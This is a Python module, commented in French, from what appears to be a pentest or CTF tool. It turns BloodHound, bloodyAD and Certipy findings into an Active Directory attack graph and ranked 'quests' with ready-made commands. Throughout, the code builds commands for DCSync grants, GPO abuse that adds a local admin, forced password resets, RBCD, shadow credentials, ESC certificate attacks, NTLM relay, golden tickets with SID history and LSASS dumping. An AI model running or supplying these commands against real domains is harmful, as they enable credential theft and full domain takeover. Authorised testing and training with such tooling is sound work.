"""
Chemins d'attaque Active Directory : ce que BloodHound, bloodyAD, Certipy et findDelegation ont
montré, croisé avec les comptes dont tu as un identifiant, devient des quêtes avec leur commande.

Les relations vont dans `adgraph.json` (à côté de state.json, qui resterait trop lourd) :

- « bh » : nœuds et droits d'une collecte BloodHound (remplacés à chaque collecte), avec en plus
  les liens de GPO (quelle OU applique quelle GPO), les confiances de domaine et les sessions
  ouvertes sur chaque machine ;
- « writable » : ce que bloodyAD dit modifiable, par compte ;
- « adcs » : les vulnérabilités ESC de la dernière analyse Certipy ;
- « delegation » : les délégations Kerberos de la dernière analyse.

Les quêtes sont recalculées à partir de là et des identifiants : un mot de passe trouvé ensuite
fait apparaître les droits de ce compte sans relancer la collecte. Rien n'est lancé tout seul.
"""

from __future__ import annotations

import json
import re
from collections import deque
from pathlib import Path

from chocoscan import filecache

FILE = "adgraph.json"
MAX_QUESTS = 15
MAX_DEPTH = 12

# Droits qui permettent de prendre la main sur la cible, selon son type, du plus direct au moins direct
_TAKE_ACCOUNT = ("ForceChangePassword", "AddKeyCredentialLink", "GenericAll", "GenericWrite", "WriteSPN",
                 "AllExtendedRights", "Owns", "WriteOwner", "WriteDacl", "ReadGMSAPassword")
_TAKE_GROUP = ("AddMember", "AddSelf", "GenericAll", "GenericWrite", "Owns", "WriteOwner", "WriteDacl")
_TAKE_COMPUTER = ("ReadLAPSPassword", "AddKeyCredentialLink", "AddAllowedToAct", "WriteAccountRestrictions",
                  "GenericAll", "GenericWrite", "AllExtendedRights", "Owns", "WriteOwner", "WriteDacl",
                  "ReadGMSAPassword")
_TAKE_DOMAIN = ("DCSync", "GenericAll", "AllExtendedRights", "WriteDacl", "Owns", "WriteOwner")
_TAKE_OTHER = ("GenericAll", "GenericWrite", "WriteDacl", "WriteOwner", "Owns", "WriteGPLink")
TAKE = {"user": _TAKE_ACCOUNT, "group": _TAKE_GROUP, "computer": _TAKE_COMPUTER, "domain": _TAKE_DOMAIN}
# Type inconnu (bloodyAD ne le donne pas) : on accepte tous les droits
_TAKE_ANY = tuple(dict.fromkeys(_TAKE_ACCOUNT + _TAKE_GROUP + _TAKE_COMPUTER))

# Groupes qui ont tout : leurs droits n'apprennent rien, et les atteindre est le but
_TIER0_RIDS = ("-512", "-519")
_TIER0_SIDS = ("s-1-5-32-544",)
# Titulaires de droits par défaut, sans intérêt comme point de départ d'un chemin
_SKIP_SOURCES = ("-512", "-516", "-518", "-519", "s-1-5-32-544", "s-1-5-18", "s-1-3-0", "s-1-5-10",
                 "s-1-5-9")
# Tout compte authentifié en fait partie
_EVERYONE = ("s-1-5-11", "s-1-1-0", "s-1-5-32-545", "authenticated users", "everyone")


# ── Fichier ──────────────────────────────────────────────────────────────────

_CACHE: dict[str, tuple[int, dict]] = {}


def load(ws_dir: Path) -> dict:
    path = Path(ws_dir) / FILE
    try:
        stamp = path.stat().st_mtime_ns
    except OSError:
        return {}
    hit = _CACHE.get(str(path))
    if hit and hit[0] == stamp:
        return hit[1]
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return {}
    data = data if isinstance(data, dict) else {}
    _CACHE[str(path)] = (stamp, data)
    return data


def merge(ws_dir: Path, found: dict) -> None:
    """Range le résultat d'un parseur AD. L'appelant tient le verrou du workspace."""
    if not found:
        return
    path = Path(ws_dir) / FILE
    data = dict(load(ws_dir))
    for key in ("bh", "adcs", "delegation"):
        if key in found:
            data[key] = found[key]
    if "writable" in found:
        data["writable"] = {**data.get("writable", {}), **found["writable"]}
    tmp = path.with_suffix(".tmp")
    tmp.write_text(json.dumps(data, ensure_ascii=False, separators=(",", ":")), encoding="utf-8")
    filecache.swap(tmp, path)
    _CACHE.pop(str(path), None)


def account(name: str) -> str:
    """« CORP\\Alice », « alice@corp.local » -> « alice » (les comptes machine gardent leur $)."""
    return (name or "").strip().split("\\")[-1].split("@")[0].lower()


def principal_from_argv(argv: list[str]) -> str:
    """Le compte avec lequel l'outil a été lancé (-u / --username)."""
    for i, a in enumerate(argv[:-1]):
        if a in ("-u", "--username"):
            return account(argv[i + 1])
    return ""


def _flat(name: str) -> str:
    return re.sub(r"\W", "", name).lower()


# ── Graphe ───────────────────────────────────────────────────────────────────

class Graph:
    def __init__(self, data: dict) -> None:
        bh = data.get("bh") or {}
        self.nodes: dict[str, dict] = {k: dict(v) for k, v in (bh.get("nodes") or {}).items()}
        self.edges: dict[str, dict[tuple[str, str], None]] = {}    # dict : un ensemble qui garde l'ordre
        self.member_of: dict[str, list[str]] = {}
        self._contains: dict[str, list[str]] = bh.get("contains") or {}
        self._gplinks: dict[str, list] = bh.get("gplinks") or {}
        self.trusts: list[dict] = bh.get("trusts") or []
        self.sessions: list[list] = bh.get("sessions") or []
        by_dn = {n["dn"].lower(): k for k, n in self.nodes.items() if n.get("dn")}
        for src, right, dst in bh.get("edges") or []:
            if right == "MemberOf":
                self.member_of.setdefault(src, []).append(dst)
            else:
                self._add(src, right, dst)
        for who, entries in (data.get("writable") or {}).items():
            for dn, name, kind, rights in entries:
                dst = by_dn.get(dn.lower()) or name.lower()
                if rights == ["GenericWrite"] and _flat(name) == _flat(who):
                    continue            # tout compte peut modifier certains de ses propres attributs
                node = self.nodes.setdefault(dst, {"name": name, "type": kind, "dn": dn})
                if not node.get("type"):
                    node["type"] = kind
                for right in rights:
                    self._add(who, right, dst)
        self._dcsync()

    def _add(self, src: str, right: str, dst: str) -> None:
        if not src.lower().endswith(_SKIP_SOURCES):     # les administrateurs ont des droits sur tout
            self.edges.setdefault(src, {})[right, dst] = None

    def _dcsync(self) -> None:
        """DCSync demande deux droits, parfois donnés au même compte par deux voies."""
        domains = [k for k, n in self.nodes.items() if n.get("type") == "domain"]
        for src in list(self.edges):
            for dom in domains:
                if ("GetChanges", dom) in self.edges[src] and ("GetChangesAll", dom) in self.edges[src]:
                    self._add(src, "DCSync", dom)

    def name(self, key: str) -> str:
        return (self.nodes.get(key) or {}).get("name") or key

    def kind(self, key: str) -> str:
        return (self.nodes.get(key) or {}).get("type", "")

    def is_tier0(self, key: str) -> bool:
        k = key.lower()
        return (k.endswith(_TIER0_RIDS) and k.count("-") > 3) or k.endswith(_TIER0_SIDS) \
            or k in ("domain admins", "enterprise admins", "administrators")

    def is_goal(self, key: str) -> bool:
        return self.is_tier0(key) or self.kind(key) == "domain" or bool((self.nodes.get(key) or {}).get("dc"))

    def closure(self, key: str) -> list[str]:
        """Le compte et tous les groupes dont il hérite."""
        seen, queue = [key], deque([key])
        while queue:
            cur = queue.popleft()
            for g in self.member_of.get(cur, []):
                if g not in seen:
                    seen.append(g)
                    queue.append(g)
        return seen

    def gpo_targets(self, gpo: str) -> list[str]:
        """Machines sous le coup d'une GPO (ignore le blocage d'héritage et les filtres WMI/sécurité)."""
        containers = [c for c, links in self._gplinks.items() if any(g == gpo for g, _ in links)]
        seen: set[str] = set(containers)
        queue: deque[str] = deque(containers)
        out: list[str] = []
        while queue:
            for child in self._contains.get(queue.popleft(), []):
                if child in seen:
                    continue
                seen.add(child)
                if self.kind(child) == "computer":
                    out.append(child)
                elif self.kind(child) in ("ou", "container"):
                    queue.append(child)
        return out

    def everyone(self) -> list[str]:
        return [k for k in set(self.edges) | set(self.nodes) if k.lower().endswith(_EVERYONE)]

    def takes(self, src: str) -> list[tuple[str, str]]:
        """Cibles que `src` peut prendre, avec le meilleur droit pour chacune."""
        best: dict[str, tuple[int, str]] = {}
        for right, dst in self.edges.get(src, {}):
            order = TAKE.get(self.kind(dst), _TAKE_OTHER if self.kind(dst) else _TAKE_ANY)
            if right in order and dst != src:
                rank = order.index(right)
                if dst not in best or rank < best[dst][0]:
                    best[dst] = (rank, right)
        return [(right, dst) for dst, (_, right) in best.items()]

    def shortest_path(self, owned: list[str]) -> list[tuple[str, str, str, str]] | None:
        """Plus court chemin des comptes contrôlés vers le domaine : [(acteur, via, droit, cible)]."""
        parent: dict[str, tuple | None] = {}
        depth: dict[str, int] = {}
        queue: deque[str] = deque()

        def take(key: str, step: tuple | None, d: int) -> str | None:
            """On contrôle `key` : ses groupes viennent avec, leurs droits sont à explorer."""
            for member in self.closure(key):
                if member in depth:
                    continue
                depth[member] = d
                parent[member] = step
                queue.append(member)
                if step and self.is_goal(member):
                    return member
            return None

        actor_of: dict[str, str] = {}
        for who in owned:
            take(who, None, 0)
            for member in self.closure(who):
                actor_of.setdefault(member, who)
        for g in self.everyone():
            take(g, None, 0)
            actor_of.setdefault(g, owned[0])
        while queue:
            src = queue.popleft()
            if depth[src] >= MAX_DEPTH:
                continue
            for right, dst in self.takes(src):
                if dst in depth:
                    continue
                actor = actor_of.get(src, src)
                found = take(dst, (actor, src, right, dst), depth[src] + 1)
                # Un compte pris agit en son nom ; un groupe rejoint, au nom de celui qui l'a rejoint
                new_actor = dst if self.kind(dst) in ("user", "computer") else actor
                for member in self.closure(dst):
                    actor_of.setdefault(member, new_actor)
                if found:
                    path, key = [], found
                    while parent.get(key):
                        step = parent[key]
                        path.append(step)
                        key = step[1]       # remonter vers le compte ou le groupe d'où part ce droit
                    return path[::-1]
        return None


# ── Commandes ────────────────────────────────────────────────────────────────

class _Ctx:
    """Ce qui remplit les commandes : domaine, DC, et le secret de chaque compte (jamais écrit en clair)."""

    def __init__(self, state, graph: Graph) -> None:
        self.dc = state.target or "<IP_DC>"
        self.domain = state.domain or "<domaine>"
        self.graph = graph
        self.secrets: dict[str, str] = {}
        for c in state.creds:
            if c.user and (c.secret or "").strip() and c.valid is not False \
                    and c.kind in ("mot de passe", "hash NTLM"):
                # un mot de passe vaut mieux qu'un hash
                if c.kind == "mot de passe" or account(c.user) not in self.secrets:
                    self.secrets[account(c.user)] = c.kind

    def bloody(self, who: str) -> str:
        secret = "':<HASH_NT>'" if self.secrets.get(who) == "hash NTLM" else "'<MDP>'"
        return f"bloodyAD --host {self.dc} -d {self.domain} -u {_q(self.graph.name(who))} -p {secret}"

    def certipy(self, sub: str, who: str) -> str:
        secret = "-hashes <HASH_NT>" if self.secrets.get(who) == "hash NTLM" else "-p '<MDP>'"
        return f"certipy-ad {sub} -u {_q(f'{who}@{self.domain}')} {secret} -dc-ip {self.dc}"


def _q(name: str) -> str:
    """Entre apostrophes si le nom n'est pas un mot simple (les noms viennent du domaine visé)."""
    name = re.sub(r"[\x00-\x1f\x7f]", "", name)
    if re.fullmatch(r"[\w.@$/:-]+", name):
        return name
    return "'" + name.replace("'", "'\\''") + "'"


def _abuse(ctx: _Ctx, actor: str, right: str, dst: str) -> tuple[str, str, str, dict]:
    """(explication, commande, outil ChocoScan, valeurs) pour exploiter un droit."""
    g = ctx.graph
    kind = g.kind(dst)
    t, me = g.name(dst), g.name(actor)
    b = ctx.bloody(actor)
    # Ces objets n'ont ni sAMAccountName ni SID utilisable : bloodyAD ne les trouve que par leur DN
    ref = (g.nodes.get(dst) or {}).get("dn", t) if kind in ("domain", "gpo", "ou", "container") else t
    if right == "DCSync" or (kind == "domain" and right in ("GenericAll", "AllExtendedRights")):
        return ("Tu as les droits de réplication : secretsdump récupère les hashs de tout le domaine.",
                "", "secretsdump", {})
    if kind == "domain":
        cmd = f"{b} add dcsync {_q(me)}"
        if right in ("Owns", "WriteOwner"):
            cmd = f"{b} set owner {_q(ref)} {_q(me)} && {b} add genericAll {_q(ref)} {_q(me)}"
        return ("Tu peux t'accorder DCSync sur le domaine, puis dumper tous les hashs avec secretsdump.",
                cmd, "bloodyad-dcsync" if right == "WriteDacl" else "", {"ad_member": me})
    if kind == "gpo":
        n = len(g.gpo_targets(dst))
        where = f"Elle s'applique à {n} machine(s) de la collecte." if n else \
            "Aucune machine de la collecte n'y est rattachée : vérifie où elle est liée avant de t'en servir."
        grant = {"WriteOwner": f"{b} set owner {_q(ref)} {_q(me)} && {b} add genericAll {_q(ref)} {_q(me)} && ",
                 "Owns": f"{b} add genericAll {_q(ref)} {_q(me)} && ",
                 "WriteDacl": f"{b} add genericAll {_q(ref)} {_q(me)} && "}.get(right, "")
        sysvol = (" Le droit accordé ne vaut que dans l'annuaire : si l'écriture dans SYSVOL est refusée, GPOddity "
                  "contourne ce cas.") if grant else ""
        # L'identifiant BloodHound est l'objectGUID : celui que pyGPOAbuse attend est dans le nom de l'objet
        m = re.match(r"(?i)cn=\{([0-9a-f-]{36})\}", ref)
        gpo_id = m.group(1) if m else "'<GUID_DE_LA_GPO>'"
        by_hash = ctx.secrets.get(actor) == "hash NTLM"
        login = _q(f"{ctx.domain}/{me}") + ("" if by_hash else ":'<MDP>'")
        account_nt = f"{ctx.domain.split('.')[0]}\\{me}"
        add_admin = _q(f'net localgroup administrators "{account_nt}" /add')
        return (f"Tu peux modifier cette GPO. {where} pyGPOAbuse y ajoute une tâche planifiée qui te rend "
                f"administrateur local au prochain rafraîchissement (90 min environ).{sysvol}",
                f"{grant}pygpoabuse.py {login}{' -hashes :<HASH_NT>' if by_hash else ''} -dc-ip {ctx.dc} "
                f"-gpo-id {gpo_id} -command {add_admin}", "", {})
    if right in ("Owns", "WriteOwner"):
        return (f"Deviens propriétaire de {t}, puis accorde-toi le contrôle total dessus.",
                f"{b} set owner {_q(ref)} {_q(me)} && {b} add genericAll {_q(ref)} {_q(me)}", "", {})
    if right == "WriteDacl":
        return (f"Tu peux modifier les droits de {t} : accorde-toi le contrôle total, puis relance la collecte.",
                f"{b} add genericAll {_q(ref)} {_q(me)}", "", {})
    if kind in ("ou", "container"):
        if right == "GenericAll":
            return (f"Accorde-toi le contrôle total sur {t} : les objets qu'elle contient en héritent (sauf les "
                    "comptes d'administration, protégés). Relance ensuite la collecte pour voir lesquels.",
                    f"{b} add genericAll {_q(ref)} {_q(me)}", "", {})
        return (f"Tu peux choisir quelles GPO s'appliquent à {t} : une GPO que tu contrôles, liée ici, toucherait "
                "toutes ses machines. À monter à la main (technique « gPLink »).", "", "", {})
    if kind == "group" or right in ("AddMember", "AddSelf"):
        return (f"Ajoute-toi au groupe {t} pour hériter de ses droits (reconnecte-toi ensuite).",
                f"{b} add groupMember {_q(t)} {_q(me)}", "bloodyad-add-member",
                {"ad_group": t, "ad_member": me})
    if right == "ReadGMSAPassword":
        return ("Compte de service géré : tu peux lire son mot de passe (hash NT).",
                f"{b} get object {_q(t)} --attr msDS-ManagedPassword", "", {})
    if right == "ReadLAPSPassword" or (kind == "computer" and right == "AllExtendedRights"):
        secret = "-H <HASH_NT>" if ctx.secrets.get(actor) == "hash NTLM" else "-p '<MDP>'"
        return (f"Lis le mot de passe administrateur local (LAPS) de {t}.",
                f"nxc ldap {ctx.dc} -d {ctx.domain} -u {_q(me)} {secret} -M laps", "", {})
    if kind == "computer":
        if right in ("AddAllowedToAct", "WriteAccountRestrictions", "GenericAll", "GenericWrite"):
            return (f"Délégation RBCD : crée un compte machine, autorise-le sur {t}, puis demande un ticket "
                    "d'administrateur avec impacket-getST.",
                    f"{b} add computer CHOCO 'Choco123!' && {b} add rbcd {_q(t)} 'CHOCO$'", "", {})
        return (f"Shadow credentials : ajoute une clé à {t} et récupère son hash NT.",
                ctx.certipy("shadow auto", actor) + f" -account {_q(t)}", "", {})
    if right in ("ForceChangePassword", "AllExtendedRights"):
        return (f"Change le mot de passe de {t} sans connaître l'ancien (visible et non réversible : "
                "préfère les shadow credentials en mission réelle).",
                f"{b} set password {_q(t)} 'Choco123!'", "", {})
    if right == "WriteSPN":
        return (f"Kerberoasting ciblé : donne un SPN à {t}, récupère son ticket et casse-le.",
                f"{b} set object {_q(t)} servicePrincipalName -v 'choco/{account(t)}'", "kerberoast", {})
    return (f"Shadow credentials : ajoute une clé à {t} et récupère son hash NT (il faut AD CS sur le "
            "domaine ; sinon, Kerberoasting ciblé ou changement de mot de passe).",
            ctx.certipy("shadow auto", actor) + f" -account {_q(t)}", "", {})


def _adcs(ctx: _Ctx, who: str, hit: dict) -> tuple[str, str, str, dict]:
    esc, template, ca = hit.get("esc", ""), hit.get("template", ""), hit.get("ca", "") or "<CA>"
    admin = f"administrator@{ctx.domain}"
    req = ctx.certipy("req", who) + f" -ca {_q(ca)}"
    then = " Puis certipy-auth avec le .pfx obtenu donne le hash NT."
    tool_values = {"ca_name": ca, "template": template}
    if esc == "ESC1":
        return ("Le modèle te laisse choisir le nom du certificat : demandes-en un au nom de l'administrateur "
                "(ajoute -sid avec son SID si l'authentification le refuse)." + then,
                f"{req} -template {_q(template)} -upn {admin}", "certipy-req", tool_values)
    if esc in ("ESC2", "ESC3"):
        return ("Demande d'abord ce certificat, puis sers-t'en pour en demander un au nom de l'administrateur "
                "(-on-behalf-of)." + then,
                f"{req} -template {_q(template)} && {req} -template User -on-behalf-of "
                f"{_q(ctx.domain.split('.')[0] + chr(92) + 'Administrator')} -pfx {_q(who + '.pfx')}",
                "certipy-req", tool_values)
    if esc == "ESC4":
        return ("Tu peux modifier le modèle : rends-le vulnérable à ESC1, exploite-le, puis restaure-le "
                "(Certipy sauvegarde l'ancienne configuration).",
                ctx.certipy("template", who) + f" -template {_q(template)} -write-default-configuration", "", {})
    if esc == "ESC6":
        return ("La CA accepte un nom alternatif choisi par le demandeur." + then,
                f"{req} -template User -upn {admin}", "certipy-req", {"ca_name": ca, "template": "User"})
    if esc == "ESC7":
        return ("Tu administres la CA : ajoute-toi comme officier, active SubCA, demande le certificat, "
                "approuve ta demande (-issue-request) et récupère-le (-retrieve).",
                ctx.certipy("ca", who) + f" -ca {_q(ca)} -add-officer {_q(who)}", "", {})
    if esc in ("ESC8", "ESC11"):
        scheme = "http" if esc == "ESC8" else "rpc"
        return ("Relais NTLM vers la CA : lance le relais, puis force un DC à s'authentifier vers toi "
                "(PetitPotam, Coercer).",
                f"certipy-ad relay -target {scheme}://<SERVEUR_CA> -ca {_q(ca)} -template DomainController", "", {})
    if esc == "ESC15":
        return ("Le modèle accepte des usages ajoutés par le demandeur." + then,
                f"{req} -template {_q(template)} -upn {admin} -application-policies 'Client Authentication'",
                "certipy-req", tool_values)
    if esc in ("ESC9", "ESC10", "ESC16"):
        return ("Pas d'extension de sécurité : avec un droit d'écriture sur un compte, change son UPN en "
                "« administrator », demande un certificat en son nom, puis remets l'UPN.",
                ctx.certipy("account update", who) + " -user <COMPTE> -upn administrator", "", {})
    if esc == "ESC13":
        return ("Ce modèle donne les droits d'un groupe : demande le certificat et authentifie-toi." + then,
                f"{req} -template {_q(template)}", "certipy-req", tool_values)
    return (hit.get("why", "") or "Voir le détail dans la sortie Certipy.", "", "", {})


# ── Quêtes ───────────────────────────────────────────────────────────────────

def _quest(qid: str, severity: str, title: str, why: str, command: str = "", tool: str = "",
           values: dict | None = None) -> dict:
    return {"id": f"ad:{qid}"[:160], "line": "side", "cat": "ad", "title": title[:160], "why": why,
            "status": "todo", "severity": severity, "command": command, "ref": "", "auto": False,
            "tool": tool, "values": values or {}}


def quests(state, data: dict) -> list[dict]:
    if not data:
        return []
    graph = Graph(data)
    ctx = _Ctx(state, graph)
    out: list[dict] = []
    owned = []
    for name in ctx.secrets:
        key = name if name in graph.nodes or name in graph.edges else None
        if key is None and f"{name}$" in graph.nodes:
            key = f"{name}$"
        owned.append(key or name)
        if key and key != name:
            ctx.secrets[key] = ctx.secrets[name]

    for who in owned:
        mine = graph.closure(who)
        if any(graph.is_tier0(m) for m in mine):
            return [_quest(f"tier0:{who}", "high", f"{graph.name(who)} est administrateur du domaine",
                           "Récupère tous les hashs du domaine, puis le flag sur le contrôleur de domaine.",
                           tool="secretsdump")]

    if owned:
        path = graph.shortest_path(owned)
        if path and len(path) > 1:
            chain = " · ".join(f"{graph.name(src)} —{right}→ {graph.name(dst)}" for _, src, right, dst in path)
            actor, _, right, dst = path[0]
            why, command, tool, values = _abuse(ctx, actor, right, dst)
            out.append(_quest(f"path:{actor}:{right}:{dst}", "high",
                              f"Chemin vers le domaine en {len(path)} étapes",
                              f"{chain}. Première étape : {why}", command, tool, values))

        # Droits directs de chaque compte contrôlé (et de ses groupes)
        controlled = {m for who in owned for m in graph.closure(who)} | set(owned)
        seen: set[str] = set()
        for who in owned:
            for src in graph.closure(who) + graph.everyone():
                for right, dst in graph.takes(src):
                    if dst in seen or dst in controlled or dst.lower().endswith(_EVERYONE):
                        continue
                    seen.add(dst)
                    why, command, tool, values = _abuse(ctx, who, right, dst)
                    via = f" (via le groupe {graph.name(src)})" if src != who else ""
                    sev = "high" if graph.is_goal(dst) or right in ("ForceChangePassword", "AddKeyCredentialLink",
                                                                    "ReadGMSAPassword", "ReadLAPSPassword") \
                        else "medium"
                    out.append(_quest(f"acl:{who}:{right}:{dst}", sev,
                                      f"{graph.name(who)} : {right} sur {graph.name(dst)}{via}",
                                      why, command, tool, values))

    # AD CS
    for hit in data.get("adcs") or []:
        who = hit.get("who") or (owned[0] if owned else "")
        if not who:
            continue
        why, command, tool, values = _adcs(ctx, who, hit)
        where = hit.get("template") or hit.get("ca", "")
        out.append(_quest(f"adcs:{hit.get('esc')}:{where}", "high", f"AD CS {hit.get('esc')} : {where}",
                          why, command, tool, values))

    # Délégations
    for d in data.get("delegation") or []:
        name, key = d.get("account", ""), account(d.get("account", ""))
        kind, rights = d.get("type", ""), d.get("rights", "")
        if kind.startswith("Constrained") and key in ctx.secrets and rights:
            proto = " -force-forwardable" if "w/o Protocol Transition" in kind else ""
            secret = "-hashes :<HASH_NT>" if ctx.secrets[key] == "hash NTLM" else ""
            login = f"{ctx.domain}/{name}" + ("" if secret else ":<MDP>")
            out.append(_quest(f"deleg:{key}:{rights}", "high", f"Délégation contrainte : {name} → {rights}",
                              "Demande un ticket au nom de l'administrateur pour ce service, puis utilise-le "
                              "avec KRB5CCNAME.",
                              f"impacket-getST -spn {_q(rights)} -impersonate Administrator -dc-ip {ctx.dc} "
                              f"{_q(login)} {secret}{proto}".rstrip()))
        elif kind == "Unconstrained":
            out.append(_quest(f"deleg:{key}:uncons", "medium", f"Délégation non contrainte : {name}",
                              "Si tu prends cette machine, force un DC à s'y authentifier (PetitPotam, "
                              "PrinterBug) et récupère son TGT."))

    # Confiances : seulement celles où l'autre domaine accepte nos comptes (Inbound, vu du nôtre)
    for tr in graph.trusts[:8]:
        if tr.get("direction") not in ("Inbound", "Bidirectional"):
            continue
        home, target = graph.name(tr["from"]).lower(), tr.get("target", "").lower()
        if tr.get("type") in ("ParentChild", "CrossLink") and not tr.get("sidfilter"):
            # Administrateurs de l'entreprise (519) : ce groupe n'existe qu'à la racine de la forêt
            rid = "519" if home.endswith(f".{target}") else "512"
            why = (f"{target} est dans la même forêt : une fois ce domaine compromis, un ticket doré avec SID history "
                   "te donne ses droits d'administration. Il faut le hash de krbtgt (secretsdump).")
            command = (f"impacket-ticketer -nthash '<HASH_KRBTGT>' -domain-sid {tr['from'].upper()} -domain {_q(home)} "
                       f"-extra-sid {tr.get('target_sid') or '<SID_CIBLE>'}-{rid} Administrator")
        else:
            why = (f"{target} accepte les comptes de ce domaine, mais filtre les SID d'administration : un ticket doré "
                   "n'y suffit pas. Énumère-le avec ton compte, en commençant par le Kerberoasting (son nom doit "
                   "se résoudre : ajoute son DC à /etc/hosts).")
            command = ""
            if owned:
                by_hash = ctx.secrets.get(owned[0]) == "hash NTLM"
                login = _q(f"{home}/{graph.name(owned[0])}") + ("" if by_hash else ":'<MDP>'")
                command = (f"impacket-GetUserSPNs -target-domain {_q(target)} {login}"
                           f"{' -hashes :<HASH_NT>' if by_hash else ''} -request")
        out.append(_quest(f"trust:{tr['from']}:{target}", "medium", f"Confiance avec {target} ({tr.get('type')})",
                          why, command))

    # Sessions d'administrateurs du domaine (sur un DC, il faudrait déjà l'être : rien à y gagner)
    for comp, user in dict.fromkeys((s[0], s[1]) for s in graph.sessions):
        if (graph.nodes.get(comp) or {}).get("dc") or not any(graph.is_tier0(m) for m in graph.closure(user)):
            continue
        short = graph.name(comp).rstrip("$").split(".")[0]
        host = f"{short}.{ctx.domain}".lower() if state.domain else short
        out.append(_quest(f"session:{comp}:{user}", "high",
                          f"{graph.name(user)} (administrateur du domaine) a une session sur {short}",
                          "Ses identifiants peuvent être en mémoire (LSASS). Il te faut d'abord un compte administrateur "
                          "local de cette machine. Une session peut s'être fermée depuis la collecte.",
                          f"nxc smb {_q(host)} -u '<ADMIN_LOCAL>' -p '<MDP>' -M lsassy"))

    # Comptes à casser hors ligne, vus dans la collecte
    users = [(k, n) for k, n in graph.nodes.items() if n.get("type") == "user" and k not in ctx.secrets]
    asrep = [n["name"] for _, n in users if n.get("asrep")]
    if asrep:
        out.append(_quest("asrep", "high", f"AS-REP roasting possible : {', '.join(asrep[:4])}",
                          "Ces comptes n'exigent pas la pré-authentification : récupère leur hash et casse-le.",
                          tool="asrep-roast"))
    spn = [n["name"] for k, n in users if n.get("spn") and k != "krbtgt"]
    if spn and owned:
        out.append(_quest("kerberoast", "medium", f"Kerberoasting possible : {', '.join(spn[:4])}",
                          "Ces comptes ont un SPN : demande leur ticket et casse-le hors ligne.",
                          tool="kerberoast"))
    rank = {"high": 0, "medium": 1, "low": 2}
    out.sort(key=lambda q: (not q["id"].startswith("ad:path:"), rank.get(q["severity"], 3)))
    return out[:MAX_QUESTS]
